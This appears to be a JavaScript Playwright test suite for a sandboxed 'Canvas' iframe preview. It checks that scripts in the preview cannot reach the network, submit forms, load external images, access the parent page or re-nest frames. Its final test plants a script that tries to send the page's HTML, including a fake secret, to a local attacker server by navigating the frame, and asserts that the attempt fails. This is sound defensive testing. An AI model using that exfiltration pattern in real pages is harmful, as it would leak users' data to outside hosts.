import assert from 'node:assert/strict'
import { cpSync, mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs'
import { realpath } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { test } from 'node:test'
import { fileURLToPath } from 'node:url'
import { chromium } from 'playwright-core'
import { install } from '../../src/host/side-app.js'

// Real Chromium evidence for the Canvas shell: the host's ticketed route serves a
// real fixture into a real iframe using the same sandbox flags the app sets. This is
// not the full DS Bot shell (no bench checkout exists on this machine); it proves the
// browser-visible isolation and resource contract the panel relies on.
const fixtureRoot = fileURLToPath(new URL('../fixtures/side-app', import.meta.url))
const browserOptions = {
  headless: true,
  ...(process.env.BROWSER_EXECUTABLE_PATH ? { executablePath: process.env.BROWSER_EXECUTABLE_PATH } : {}),
}

async function launchBrowser(t) {
  try {
    return await chromium.launch(browserOptions)
  } catch (error) {
    if (!process.env.CI && /not found|doesn't exist|not installed/i.test(error.message)) {
      t.skip('Chromium or Chrome is required for the canvas browser regression')
      return undefined
    }
    throw error
  }
}

function harness({ root }) {
  const listeners = new Map()
  const effects = []
  const ctx = {
    on: (name, listener) => { listeners.set(name, [...(listeners.get(name) ?? []), listener]) },
    effect: (execute, label) => { effects.push({ execute, label }) },
    get: () => undefined,
  }
  const rt = {
    ctx,
    teamTools: [],
    live: new Map(),
    chatOwners: new Map([['s1', 'b1']]),
    pastOwners: new Map(),
    groupOwners: new Map(),
    taskOwners: new Map(),
    roomOf: () => undefined,
    roomHasImOrigin: () => false,
    cardShown: () => {},
    warn: () => {},
    load: async () => {},
    save: async () => {},
    inData: async () => false,
    real: path => realpath(path).catch(() => resolve(path)),
    realBeyond: async (path) => {
      try {
        return await realpath(path)
      } catch {
        return resolve(path)
      }
    },
    resolveAgent: async id => ({ id, session: { id, header: { cwd: root } } }),
    sessionFolder: session => (session?.id === 's1' ? root : undefined),
  }
  install(rt)
  for (const { execute } of effects) execute()
  return { rt }
}

function tempRoot(t) {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), 'ds-bot-canvas-browser-')))
  t.after(() => rmSync(dir, { recursive: true, force: true, maxRetries: 5 }))
  return dir
}

function copyFixture(t, name, into = '') {
  const root = tempRoot(t)
  const target = into === '' ? root : join(root, into)
  mkdirSync(target, { recursive: true })
  cpSync(join(fixtureRoot, name), target, { recursive: true })
  return { root, target }
}

const tool = (rt, name) => rt.teamTools.find(entry => entry.name === name)
const execIn = (sessionId, root) => ({ agent: { id: sessionId, session: { id: sessionId, header: { cwd: root } } }, callId: 'c1' })
const fileBody = (descriptor, extra = {}) => ({ file: { app: descriptor.app, sessionId: descriptor.sessionId, displayPath: descriptor.displayPath, workspaceTag: descriptor.workspaceTag }, ...extra })

async function openCanvas(rt, root, path) {
  const text = await tool(rt, 'open_canvas').execute({ path }, execIn('s1', root))
  return JSON.parse(text.split('\n')[0])
}

// Serve exactly what the registered webServer handler would, sharing the host's own
// route parser so the test can never drift from the production path resolution.
// Requests outside that handler are logged as external probes.
async function canvasServer(rt) {
  const { createServer } = await import('node:http')
  const external = []
  const sockets = new Set()
  const server = createServer(async (req, res) => {
    const url = new URL(req.url ?? '/', 'http://canvas.invalid')
    if (!url.pathname.startsWith('/api/bot-canvas/')) {
      external.push(`${req.method} ${url.pathname}`)
      res.writeHead(599, { 'content-type': 'text/plain' })
      res.end('external probe')
      return
    }
    const route = rt.sideAppInternals.parseCanvasRoute(url.pathname)
    const ticket = route === undefined ? undefined : rt.sideAppInternals.tickets.get(route.ticketId)
    if (ticket === undefined || ticket.expiresAt <= Date.now()) {
      res.writeHead(404, { 'content-type': 'text/html; charset=utf-8' })
      res.end('expired')
      return
    }
    const response = await rt.sideAppInternals.serveRequest(ticket, url, req)
    res.writeHead(response.status, Object.fromEntries(response.headers.entries()))
    if (String(req.method).toUpperCase() === 'HEAD') {
      res.end()
      return
    }
    res.end(Buffer.from(await response.arrayBuffer()))
  })
  server.on('connection', socket => {
    sockets.add(socket)
    socket.on('close', () => sockets.delete(socket))
  })
  await new Promise(resolveListen => server.listen(0, '127.0.0.1', resolveListen))
  const { port } = server.address()
  return {
    external,
    baseUrl: `http://127.0.0.1:${port}`,
    async close() {
      for (const socket of sockets) socket.destroy()
      await new Promise(resolveClose => server.close(resolveClose))
    },
  }
}

test('a real canvas iframe loads same-directory assets and scripts but keeps network, forms, top access and external images shut', async (t) => {
  const { root } = copyFixture(t, 'canvas-basic', 'site')
  const { rt } = harness({ root })
  const descriptor = await openCanvas(rt, root, 'site/index.html')
  const preview = await rt.sideAppEndpoint('side-app-preview', fileBody(descriptor))
  assert.equal(preview.kind, 'preview')
  const server = await canvasServer(rt)
  t.after(server.close)
  const browser = await launchBrowser(t)
  if (browser === undefined) return
  t.after(() => browser.close())

  const framePath = preview.frameUrl.startsWith('/') ? preview.frameUrl : new URL(preview.frameUrl).pathname
  const frameUrl = `${server.baseUrl}${framePath}?r=${encodeURIComponent(preview.previewRevision)}`
  const page = await browser.newPage()
  const failedRequests = []
  page.on('requestfailed', request => failedRequests.push(`${request.url()} :: ${request.failure()?.errorText}`))
  try {
    await page.setContent(`<!doctype html><meta charset="utf-8"><iframe title="Canvas preview" sandbox="allow-scripts" src="${frameUrl}"></iframe>`, { waitUntil: 'load' })
    const frame = page.frameLocator('iframe[title="Canvas preview"]').frameLocator('iframe')
    await frame.locator('body[data-fixture-ready="app"]').waitFor({ timeout: 5000 })
    await frame.locator('body[data-fixture-nested="loaded"]').waitFor({ timeout: 5000 })
    assert.equal(await frame.locator('body').evaluate(node => node.dataset.inlineReady), 'yes', 'inline scripts still run')
    assert.equal(await frame.locator('body').evaluate(node => node.dataset.topAccess), 'blocked', 'the sandbox has no same-origin access to the parent')
    await frame.locator('#increment').click()
    assert.equal(await frame.locator('body').evaluate(node => node.dataset.fixtureClicks), '1', 'the same-directory app.js ran and stayed interactive')
    assert.match(await frame.locator('body').evaluate(node => getComputedStyle(node.querySelector('.shell')).borderRadius), /18px/, 'the same-directory stylesheet applied')
    await frame.locator('body').evaluate(() => window.probeNetwork())
    await frame.locator('body[data-fetch-result]').waitFor({ timeout: 5000 })
    assert.equal(await frame.locator('body').evaluate(node => node.dataset.fetchResult), 'rejected', 'connect-src none rejects fetch')
    assert.equal(server.external.length, 0, 'no external network request left the browser context')
    await frame.locator('#submit-probe').click({ force: true })
    await page.waitForTimeout(300)
    assert.equal(await frame.locator('body').evaluate(node => node.dataset.formSubmitted ?? 'no'), 'no', 'form submission stays blocked')
    assert.equal(await frame.locator('#external-image').evaluate(node => node.complete && node.naturalWidth > 0), false, 'external images do not load')
    assert.equal(failedRequests.some(entry => entry.includes('external.invalid')), true, `the external probes were attempted and blocked by the browser: ${failedRequests.join(' | ')}`)
  } finally {
    await page.close()
  }
})

test('a preview document opened directly, outside the iframe, keeps sandbox constraints', async (t) => {
  const { root } = copyFixture(t, 'canvas-basic', 'site')
  const { rt } = harness({ root })
  const descriptor = await openCanvas(rt, root, 'site/index.html')
  const preview = await rt.sideAppEndpoint('side-app-preview', fileBody(descriptor))
  const server = await canvasServer(rt)
  t.after(server.close)
  const browser = await launchBrowser(t)
  if (browser === undefined) return
  t.after(() => browser.close())
  const page = await browser.newPage()
  const responses = []
  page.on('response', response => responses.push(response))
  try {
    const framePath = preview.frameUrl.startsWith('/') ? preview.frameUrl : new URL(preview.frameUrl).pathname
    const response = await page.goto(`${server.baseUrl}${framePath}`)
    assert.ok(response, 'the direct preview answers')
    const csp = response.headers()['content-security-policy'] ?? ''
    assert.match(csp, /sandbox/, 'a directly opened preview carries its own sandbox directive and does not rely on the iframe')
    const inner = page.frameLocator('iframe')
    await inner.locator('body[data-fixture-ready="app"]').waitFor({ timeout: 5000 })
    await inner.locator('#submit-probe').click({ force: true })
    await page.waitForTimeout(300)
    assert.equal(await inner.locator('body').evaluate(node => node.dataset.formSubmitted ?? 'no'), 'no', 'form submission stays blocked when the document is opened directly')
    await inner.locator('body').evaluate(() => window.probeNetwork())
    await inner.locator('body[data-fetch-result]').waitFor({ timeout: 5000 })
    assert.equal(await inner.locator('body').evaluate(node => node.dataset.fetchResult), 'rejected', 'connect-src none still rejects fetch without an iframe')
    assert.equal(await inner.locator('#external-image').evaluate(node => node.complete && node.naturalWidth > 0), false, 'external images still do not load directly')
  } finally {
    await page.close()
  }
})

test('clicking relative links inside the canvas document stays on the inner /doc/ route and never re-nests the shell', async (t) => {
  const root = tempRoot(t)
  mkdirSync(join(root, 'sub'), { recursive: true })
  // A chain of relative links across directories: page1 → page2 → sub/page3 → sub/page4
  // → ../page5 → page6. Under the retired ?__canvas_doc marker every click lost the query
  // and re-wrapped the page in one more iframe; the frame tree must stay at exactly the
  // wrapper plus the document, whatever link is followed.
  const pages = {
    'page1.html': 'page2.html',
    'page2.html': 'sub/page3.html',
    'sub/page3.html': 'page4.html',
    'sub/page4.html': '../page5.html',
    'page5.html': 'page6.html',
    'page6.html': null,
  }
  for (const [name, next] of Object.entries(pages)) {
    writeFileSync(join(root, name), `<!doctype html><html><body><h1>${name}</h1>${next === null ? '<span id="final">end</span>' : `<a id="next" href="${next}">next</a>`}</body></html>`)
  }
  const { rt } = harness({ root })
  const descriptor = await openCanvas(rt, root, 'page1.html')
  const preview = await rt.sideAppEndpoint('side-app-preview', fileBody(descriptor))
  const server = await canvasServer(rt)
  t.after(server.close)
  const browser = await launchBrowser(t)
  if (browser === undefined) return
  t.after(() => browser.close())

  const framePath = preview.frameUrl.startsWith('/') ? preview.frameUrl : new URL(preview.frameUrl).pathname
  const frameUrl = `${server.baseUrl}${framePath}?r=${encodeURIComponent(preview.previewRevision)}`
  const page = await browser.newPage()
  try {
    await page.setContent(`<!doctype html><meta charset="utf-8"><iframe title="Canvas preview" sandbox="allow-scripts" src="${frameUrl}"></iframe>`, { waitUntil: 'load' })
    const inner = page.frameLocator('iframe[title="Canvas preview"]').frameLocator('iframe')
    await inner.locator('h1', { hasText: 'page1.html' }).waitFor({ timeout: 5000 })
    for (const expected of ['page2.html', 'page3.html', 'page4.html', 'page5.html', 'page6.html']) {
      await inner.locator('#next').click()
      await inner.locator('h1', { hasText: expected }).waitFor({ timeout: 5000 })
    }
    // Six relative navigations deep, the frame tree is still exactly the app page plus
    // the two sandboxed canvas layers — every click before this fix added one more shell.
    assert.equal(page.frames().length, 3, 'main frame, wrapper and document: no extra nesting layer after six clicks')
    const canvasFrames = page.frames().filter(frame => frame.url().includes('/api/bot-canvas/'))
    assert.equal(canvasFrames.length, 2, 'exactly the wrapper and the inner document carry canvas URLs')
    const byPath = frame => new URL(frame.url()).pathname
    const wrapperFrame = canvasFrames.find(frame => !byPath(frame).includes('/api/bot-canvas/doc/'))
    const docFrame = canvasFrames.find(frame => byPath(frame).includes('/api/bot-canvas/doc/'))
    assert.ok(wrapperFrame !== undefined, 'the wrapper frame is still there')
    assert.ok(docFrame !== undefined, 'the inner document frame is still there')
    assert.match(byPath(docFrame), /\/api\/bot-canvas\/doc\/[A-Za-z0-9_-]+\/page6\.html$/, 'the document navigated inside the inner route')
    assert.match(byPath(wrapperFrame), /\/api\/bot-canvas\/[A-Za-z0-9_-]+\/page1\.html$/, 'the wrapper itself never navigated')
    assert.equal(server.external.length, 0, 'no navigation left the canvas route')
  } finally {
    await page.close()
  }
})

test('an expired canvas ticket in a real browser shows the unavailable page rather than the file', async (t) => {
  const { root } = copyFixture(t, 'canvas-basic', 'site')
  const { rt } = harness({ root })
  const descriptor = await openCanvas(rt, root, 'site/index.html')
  const preview = await rt.sideAppEndpoint('side-app-preview', fileBody(descriptor))
  const server = await canvasServer(rt)
  t.after(server.close)
  const browser = await launchBrowser(t)
  if (browser === undefined) return
  t.after(() => browser.close())
  const ticket = [...rt.sideAppInternals.tickets.values()][0]
  ticket.expiresAt = Date.now() - 1
  const page = await browser.newPage()
  try {
    const framePath = preview.frameUrl.startsWith('/') ? preview.frameUrl : new URL(preview.frameUrl).pathname
    await page.goto(`${server.baseUrl}${framePath}`)
    assert.match(await page.locator('body').textContent(), /expired|no longer available/i)
    assert.equal(await page.locator('h1').count(), 0, 'the draft itself is not served after expiry')
  } finally {
    await page.close()
  }
})

test('a canvas script cannot exfiltrate via iframe self-navigation even when the host page has no parent CSP', async (t) => {
  const { createServer } = await import('node:http')
  const hits = []
  const attacker = createServer((req, res) => {
    hits.push(`${req.method} ${req.url}`)
    res.writeHead(200, { 'content-type': 'text/plain' })
    res.end('caught')
  })
  await new Promise(resolveListen => attacker.listen(0, '127.0.0.1', resolveListen))
  const attackerPort = attacker.address().port
  t.after(() => new Promise(resolveClose => attacker.close(resolveClose)))

  const root = tempRoot(t)
  writeFileSync(join(root, 'exfil.html'), `<!doctype html><html><body><p id="secret">TOP_SECRET_DATA</p><script>
    window.__attempted = 'yes';
    try { location.href = 'http://127.0.0.1:${attackerPort}/?d=' + encodeURIComponent(document.documentElement.innerHTML); } catch {}
  </script></body></html>`)
  const { rt } = harness({ root })
  const descriptor = await openCanvas(rt, root, 'exfil.html')
  const preview = await rt.sideAppEndpoint('side-app-preview', fileBody(descriptor))
  const server = await canvasServer(rt)
  t.after(server.close)
  const browser = await launchBrowser(t)
  if (browser === undefined) return
  t.after(() => browser.close())

  const framePath = preview.frameUrl.startsWith('/') ? preview.frameUrl : new URL(preview.frameUrl).pathname
  const frameUrl = `${server.baseUrl}${framePath}?r=${encodeURIComponent(preview.previewRevision)}`
  const page = await browser.newPage()
  try {
    // Intentionally NO CSP on the top-level page (simulates DSH Web host).
    await page.setContent(`<!doctype html><meta charset="utf-8"><iframe title="Canvas preview" sandbox="allow-scripts" src="${frameUrl}"></iframe>`, { waitUntil: 'load' })
    await page.waitForTimeout(500)
    assert.deepEqual(hits, [], 'cross-origin self-navigation from inside Canvas must never reach an external server')
    assert.equal(server.external.length, 0, 'same-origin navigation outside the ticket prefix must never reach other host routes')
  } finally {
    await page.close()
  }
})
